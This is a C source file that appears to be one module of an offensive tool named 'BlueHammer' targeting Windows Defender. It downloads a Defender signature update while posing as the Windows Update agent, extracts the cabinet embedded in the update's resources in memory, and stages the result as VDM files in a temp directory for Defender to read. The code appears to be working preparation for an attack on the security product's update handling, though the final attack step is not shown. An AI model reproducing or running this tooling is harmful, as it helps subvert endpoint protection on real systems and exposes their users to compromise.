#include "update.h"
#include <wininet.h>
#include <fdi.h>
#include <shlwapi.h>

#pragma comment(lib, "wininet.lib")
#pragma comment(lib, "cabinet.lib")
#pragma comment(lib, "shlwapi.lib")

// ---------------------------------------------------------------------------
// FDI callback context for in-memory cabinet extraction
// ---------------------------------------------------------------------------

typedef struct _CAB_MEM_CTX {
    // Input cabinet data
    PBYTE   pCabData;
    DWORD   cbCabData;
    DWORD   dwReadOffset;

    // Output extracted data
    PBYTE   pOutput;
    DWORD   cbOutput;
    DWORD   cbOutputAlloc;
} CAB_MEM_CTX;

// FDI memory callbacks
static FNALLOC(FdiAlloc)    { return HeapAlloc(GetProcessHeap(), 0, cb); }
static FNFREE(FdiFree)      { HeapFree(GetProcessHeap(), 0, pv); }

// Global context for FDI callbacks (FDI passes file handles, not user context)
static CAB_MEM_CTX* g_pFdiCtx = NULL;

// FDI file I/O callbacks — operate on in-memory buffer via global context
// hf == 0x1000 means cabinet input, hf == 0x2000 means output
#define FDI_HANDLE_CAB    0x1000
#define FDI_HANDLE_OUTPUT 0x2000

static FNOPEN(FdiOpen)
{
    // FDI opens the cabinet file by name — return our input handle marker
    return (INT_PTR)FDI_HANDLE_CAB;
}

static FNREAD(FdiRead)
{
    if (!g_pFdiCtx) return -1;

    // Only read from the cabinet input
    DWORD cbAvail = g_pFdiCtx->cbCabData - g_pFdiCtx->dwReadOffset;
    DWORD cbCopy = (cb < (UINT)cbAvail) ? cb : cbAvail;

    memcpy(pv, g_pFdiCtx->pCabData + g_pFdiCtx->dwReadOffset, cbCopy);
    g_pFdiCtx->dwReadOffset += cbCopy;
    return (UINT)cbCopy;
}

static FNWRITE(FdiWrite)
{
    if (!g_pFdiCtx) return -1;

    // Write extracted data to output buffer
    DWORD cbNeeded = g_pFdiCtx->cbOutput + cb;
    if (cbNeeded > g_pFdiCtx->cbOutputAlloc) {
        DWORD cbNew = g_pFdiCtx->cbOutputAlloc ? g_pFdiCtx->cbOutputAlloc * 2 : 65536;
        while (cbNew < cbNeeded) cbNew *= 2;
        PBYTE pNew = (PBYTE)HeapReAlloc(GetProcessHeap(), 0, g_pFdiCtx->pOutput, cbNew);
        if (!pNew) return -1;
        g_pFdiCtx->pOutput = pNew;
        g_pFdiCtx->cbOutputAlloc = cbNew;
    }

    memcpy(g_pFdiCtx->pOutput + g_pFdiCtx->cbOutput, pv, cb);
    g_pFdiCtx->cbOutput += cb;
    return cb;
}

static FNCLOSE(FdiClose) { return 0; }
static FNSEEK(FdiSeek)
{
    if (!g_pFdiCtx) return -1;

    switch (seektype) {
    case SEEK_SET: g_pFdiCtx->dwReadOffset = dist; break;
    case SEEK_CUR: g_pFdiCtx->dwReadOffset += dist; break;
    case SEEK_END: g_pFdiCtx->dwReadOffset = g_pFdiCtx->cbCabData + dist; break;
    }
    return g_pFdiCtx->dwReadOffset;
}

// FDI notification callback
static FNFDINOTIFY(FdiNotify)
{
    switch (fdint) {
    case fdintCOPY_FILE:
        // Return output handle marker — FDI will pass this to write/close
        return (INT_PTR)FDI_HANDLE_OUTPUT;

    case fdintCLOSE_FILE_INFO:
        return TRUE;

    default:
        return 0;
    }
}

// ---------------------------------------------------------------------------
// PE resource parsing — find embedded cabinet in .rsrc section
// ---------------------------------------------------------------------------

BOOL ParsePEResourceCab(PBYTE pPE, DWORD cbPE, PBYTE* ppCab, DWORD* pcbCab)
{
    if (cbPE < sizeof(IMAGE_DOS_HEADER)) return FALSE;

    IMAGE_DOS_HEADER* pDos = (IMAGE_DOS_HEADER*)pPE;
    if (pDos->e_magic != IMAGE_DOS_SIGNATURE) {
        LOG_ERR("Invalid DOS signature");
        return FALSE;
    }

    IMAGE_NT_HEADERS* pNt = (IMAGE_NT_HEADERS*)(pPE + pDos->e_lfanew);
    if ((PBYTE)pNt + sizeof(IMAGE_NT_HEADERS) > pPE + cbPE) return FALSE;
    if (pNt->Signature != IMAGE_NT_SIGNATURE) {
        LOG_ERR("Invalid PE signature");
        return FALSE;
    }

    // Find .rsrc section
    IMAGE_SECTION_HEADER* pSec = IMAGE_FIRST_SECTION(pNt);
    WORD nSections = pNt->FileHeader.NumberOfSections;

    for (WORD i = 0; i < nSections; i++) {
        if (memcmp(pSec[i].Name, ".rsrc", 5) == 0) {
            DWORD dwOffset = pSec[i].PointerToRawData;
            DWORD dwSize = pSec[i].SizeOfRawData;

            if (dwOffset + dwSize > cbPE) {
                LOG_ERR(".rsrc section extends beyond file");
                return FALSE;
            }

            // Scan .rsrc for cabinet signature "MSCF"
            PBYTE pRsrc = pPE + dwOffset;
            for (DWORD j = 0; j + 4 <= dwSize; j++) {
                if (memcmp(pRsrc + j, "MSCF", 4) == 0) {
                    // Validate cabinet header — size field at offset 8
                    if (j + 36 <= dwSize) {
                        DWORD cbCab = *(DWORD*)(pRsrc + j + 8);
                        if (cbCab > 0 && j + cbCab <= dwSize) {
                            *ppCab = pRsrc + j;
                            *pcbCab = cbCab;
                            LOG_OK("Found cabinet at .rsrc+0x%X, size %u bytes", j, cbCab);
                            return TRUE;
                        }
                    }
                }
            }
            LOG_ERR("No MSCF cabinet found in .rsrc section");
            return FALSE;
        }
    }

    LOG_ERR(".rsrc section not found in PE");
    return FALSE;
}

// ---------------------------------------------------------------------------
// In-memory cabinet extraction using FDI
// ---------------------------------------------------------------------------

BOOL ExtractCabinetInMemory(PBYTE pCab, DWORD cbCab, PBYTE* ppOut, DWORD* pcbOut)
{
    ERF erf = { 0 };
    CAB_MEM_CTX ctx = { 0 };

    ctx.pCabData = pCab;
    ctx.cbCabData = cbCab;
    ctx.dwReadOffset = 0;
    ctx.pOutput = (PBYTE)HeapAlloc(GetProcessHeap(), 0, 65536);
    ctx.cbOutput = 0;
    ctx.cbOutputAlloc = 65536;

    if (!ctx.pOutput) {
        LOG_ERR("HeapAlloc failed for extraction buffer");
        return FALSE;
    }

    // Set global context for FDI callbacks
    g_pFdiCtx = &ctx;

    HFDI hFdi = FDICreate(
        FdiAlloc, FdiFree,
        FdiOpen, FdiRead, FdiWrite, FdiClose, FdiSeek,
        cpuUNKNOWN, &erf
    );

    if (!hFdi) {
        LOG_ERR("FDICreate failed: %d/%d", erf.erfOper, erf.erfType);
        HeapFree(GetProcessHeap(), 0, ctx.pOutput);
        g_pFdiCtx = NULL;
        return FALSE;
    }

    // FDICopy — cabinet name must be non-empty for FDI to call open
    BOOL bResult = FDICopy(
        hFdi,
        "update.cab",   // cabinet filename (FDI passes to FdiOpen)
        "",             // cabinet path
        0,              // flags
        FdiNotify,
        NULL,           // decrypt function
        NULL            // user context (we use global)
    );

    FDIDestroy(hFdi);
    g_pFdiCtx = NULL;

    if (!bResult || ctx.cbOutput == 0) {
        LOG_ERR("FDICopy failed or produced no output");
        HeapFree(GetProcessHeap(), 0, ctx.pOutput);
        return FALSE;
    }

    *ppOut = ctx.pOutput;
    *pcbOut = ctx.cbOutput;
    LOG_OK("Extracted %u bytes from cabinet", ctx.cbOutput);
    return TRUE;
}

// ---------------------------------------------------------------------------
// Download Defender signature update
// ---------------------------------------------------------------------------

BOOL DownloadDefenderUpdate(PBYTE* ppPayload, DWORD* pcbOut)
{
    HINTERNET hInet = NULL;
    HINTERNET hUrl = NULL;
    PBYTE pBuf = NULL;
    DWORD cbBuf = 0;
    DWORD cbAlloc = 1024 * 1024;  // Start with 1MB
    BOOL bResult = FALSE;

    printf("[*] DownloadDefenderUpdate: entering\n"); fflush(stdout);

    hInet = InternetOpenW(
        L"Windows-Update-Agent/10.0",
        INTERNET_OPEN_TYPE_PRECONFIG,
        NULL, NULL, 0
    );
    if (!hInet) {
        printf("[-] InternetOpenW failed: %lu\n", GetLastError()); fflush(stdout);
        return FALSE;
    }
    printf("[+] InternetOpenW ok\n"); fflush(stdout);

    hUrl = InternetOpenUrlW(
        hInet,
        UPDATE_URL,
        NULL, 0,
        INTERNET_FLAG_RELOAD | INTERNET_FLAG_NO_CACHE_WRITE,
        0
    );
    if (!hUrl) {
        LOG_ERR("InternetOpenUrlW failed: %u", GetLastError());
        goto cleanup;
    }

    pBuf = (PBYTE)HeapAlloc(GetProcessHeap(), 0, cbAlloc);
    if (!pBuf) goto cleanup;

    // Read in chunks
    while (TRUE) {
        DWORD cbRead = 0;
        if (cbBuf + 8192 > cbAlloc) {
            cbAlloc *= 2;
            PBYTE pNew = (PBYTE)HeapReAlloc(GetProcessHeap(), 0, pBuf, cbAlloc);
            if (!pNew) goto cleanup;
            pBuf = pNew;
        }

        if (!InternetReadFile(hUrl, pBuf + cbBuf, 8192, &cbRead))
            goto cleanup;
        if (cbRead == 0) break;  // EOF
        cbBuf += cbRead;
    }

    LOG_OK("Downloaded %u bytes", cbBuf);

    // The download is a PE with an embedded cabinet in .rsrc
    // Parse PE → find cab → extract → return payload
    {
    PBYTE pCab = NULL;
    DWORD cbCab = 0;

    if (!ParsePEResourceCab(pBuf, cbBuf, &pCab, &cbCab)) {
        LOG_ERR("Failed to find cabinet in downloaded PE");
        goto cleanup;
    }

    if (!ExtractCabinetInMemory(pCab, cbCab, ppPayload, pcbOut)) {
        LOG_ERR("Failed to extract cabinet");
        goto cleanup;
    }

    bResult = TRUE;
    } // end scope for pCab/cbCab

cleanup:
    if (hUrl) InternetCloseHandle(hUrl);
    if (hInet) InternetCloseHandle(hInet);
    if (pBuf) HeapFree(GetProcessHeap(), 0, pBuf);
    return bResult;
}

// ---------------------------------------------------------------------------
// Stage extracted VDM files in temp directory
// ---------------------------------------------------------------------------

BOOL PrepareUpdateDirectory(PBYTE pPayload, DWORD cbPayload, WCHAR* wszOutDir)
{
    // Create temp directory under Defender's update base
    WCHAR wszTemp[MAX_PATH];
    GetTempPathW(MAX_PATH, wszTemp);

    WCHAR wszGuid[40];
    GUID guid;
    CoCreateGuid(&guid);
    StringFromGUID2(guid, wszGuid, 40);

    wsprintfW(wszOutDir, L"%s\\BlueHammer_%s", wszTemp, wszGuid);
    CreateDirectoryW(wszOutDir, NULL);

    // Write mpasbase.vdm — the file Defender will try to read
    WCHAR wszVdm[MAX_PATH];
    wsprintfW(wszVdm, L"%s\\mpasbase.vdm", wszOutDir);

    HANDLE hFile = CreateFileW(
        wszVdm,
        GENERIC_WRITE,
        0,
        NULL,
        CREATE_ALWAYS,
        FILE_ATTRIBUTE_NORMAL,
        NULL
    );
    if (hFile == INVALID_HANDLE_VALUE) {
        LOG_ERR("Failed to create mpasbase.vdm: %u", GetLastError());
        return FALSE;
    }

    DWORD cbWritten;
    WriteFile(hFile, pPayload, cbPayload, &cbWritten, NULL);
    CloseHandle(hFile);

    // Write mpavbase.vdm (secondary file Defender expects)
    wsprintfW(wszVdm, L"%s\\mpavbase.vdm", wszOutDir);
    hFile = CreateFileW(wszVdm, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile != INVALID_HANDLE_VALUE) {
        WriteFile(hFile, pPayload, (cbPayload < 4096 ? cbPayload : 4096), &cbWritten, NULL);
        CloseHandle(hFile);
    }

    LOG_OK("Staged update directory: %S", wszOutDir);
    return TRUE;
}
